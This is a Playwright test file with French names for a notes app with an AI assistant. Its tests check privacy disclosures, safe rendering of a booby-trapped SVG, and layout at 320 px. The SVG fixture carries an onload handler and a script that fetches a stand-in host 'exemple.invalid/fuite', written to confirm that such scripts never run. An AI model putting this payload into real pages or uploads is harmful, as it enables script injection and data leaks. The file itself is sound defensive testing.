// Ce qui part vers l'IA est dit là où l'on demande ; un SVG piégé reste une image ; rien n'est coupé à 320 px.
import { expect, test, type Page } from '@playwright/test';
import { COFFRE_BASE, FauxGitHub, ouvrir, relier } from './faux.ts';

test.use({ serviceWorkers: 'block' });
const aller = (p: Page, h: string) => p.evaluate((x) => (location.hash = x), h);
const PIEGE = '<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="120" height="80" onload="top.pirate=1"><script>top.pirate=1;fetch("https://exemple.invalid/fuite")</script><image xlink:href="https://exemple.invalid/x.png" width="10" height="10"/><rect width="120" height="80" fill="teal"/></svg>';

test('la question et les réglages disent que les titres des notes partent avec la demande', async ({ page, context }) => {
  await new FauxGitHub(COFFRE_BASE).brancher(context);
  await relier(page, 'PC');
  await aller(page, 'assistant');
  await expect(page.getByText(/reçoit ta question, les notes utiles et leurs titres\. .* les titres de toutes les autres partent aussi/)).toBeVisible();
  await aller(page, 'reglages/ia');
  await expect(page.getByText(/les titres de toutes les autres et les noms de tes dossiers partent aussi/)).toBeVisible();
});

test('un SVG du coffre s’affiche sans script ni appel, et son adresse ne s’ouvre pas', async ({ page, context }) => {
  const g = new FauxGitHub({ ...COFFRE_BASE, 'img/piege.svg': PIEGE, '20 RESOURCES/Croquis.md': '# Croquis\n\n![[piege.svg]]\n\nFin.\n' });
  await g.brancher(context);
  const appels: string[] = [];
  context.on('request', (r) => void (r.url().includes('exemple.invalid') && appels.push(r.url())));
  await relier(page, 'PC');
  await aller(page, `note/${encodeURIComponent('20 RESOURCES/Croquis.md')}`);
  const image = page.locator('img[alt="piege.svg"]').first();
  await expect(image).toBeVisible();
  await expect.poll(() => image.evaluate((i: HTMLImageElement) => i.naturalWidth)).toBe(120);
  await expect(page.locator('svg script, object, embed, iframe')).toHaveCount(0);
  // L'adresse ne mène plus à rien : ni page, ni lecture.
  await expect.poll(() => image.evaluate((i: HTMLImageElement) => fetch(i.src).then(() => 'lisible', () => 'retirée'))).toBe('retirée');
  expect(await page.evaluate(() => (window as unknown as { pirate?: number }).pirate)).toBeUndefined();
  expect(appels).toEqual([]);
  // L'image reste là quand on quitte la note et qu'on y revient.
  await aller(page, 'jour');
  await aller(page, `note/${encodeURIComponent('20 RESOURCES/Croquis.md')}`);
  await expect.poll(() => page.locator('img[alt="piege.svg"]').first().evaluate((i: HTMLImageElement) => i.naturalWidth)).toBe(120);
});

test('à 320 px, ni le bouton du message ni les pastilles d’une note ne sont coupés', async ({ page }) => {
  await page.setViewportSize({ width: 320, height: 640 });
  await ouvrir(page);
  await page.getByRole('button', { name: /Découvrir avec un exemple/ }).click();
  const retirer = page.locator('#avis button');
  await expect(retirer).toHaveText('Retirer');
  // Une seule ligne de texte dans le bouton.
  expect(await retirer.evaluate((b) => { const r = document.createRange(); r.selectNodeContents(b); return r.getClientRects().length; })).toBe(1);
  const avis = (await page.locator('#avis').boundingBox())!;
  expect(avis.x).toBeGreaterThanOrEqual(0);
  expect(avis.x + avis.width).toBeLessThanOrEqual(320);
  await aller(page, 'notes');
  await page.getByRole('button', { name: /CR Point formation/ }).first().click();
  const pastilles = page.locator('.resume .puce > span');
  await expect(pastilles.first()).toBeVisible();
  expect(await pastilles.count()).toBeGreaterThan(1);
  for (const p of await pastilles.all()) {
    expect(await p.evaluate((s) => s.scrollWidth - s.clientWidth), (await p.textContent())!).toBeLessThanOrEqual(0);
    const b = (await p.boundingBox())!;
    expect(b.x + b.width).toBeLessThanOrEqual(304);
  }
});
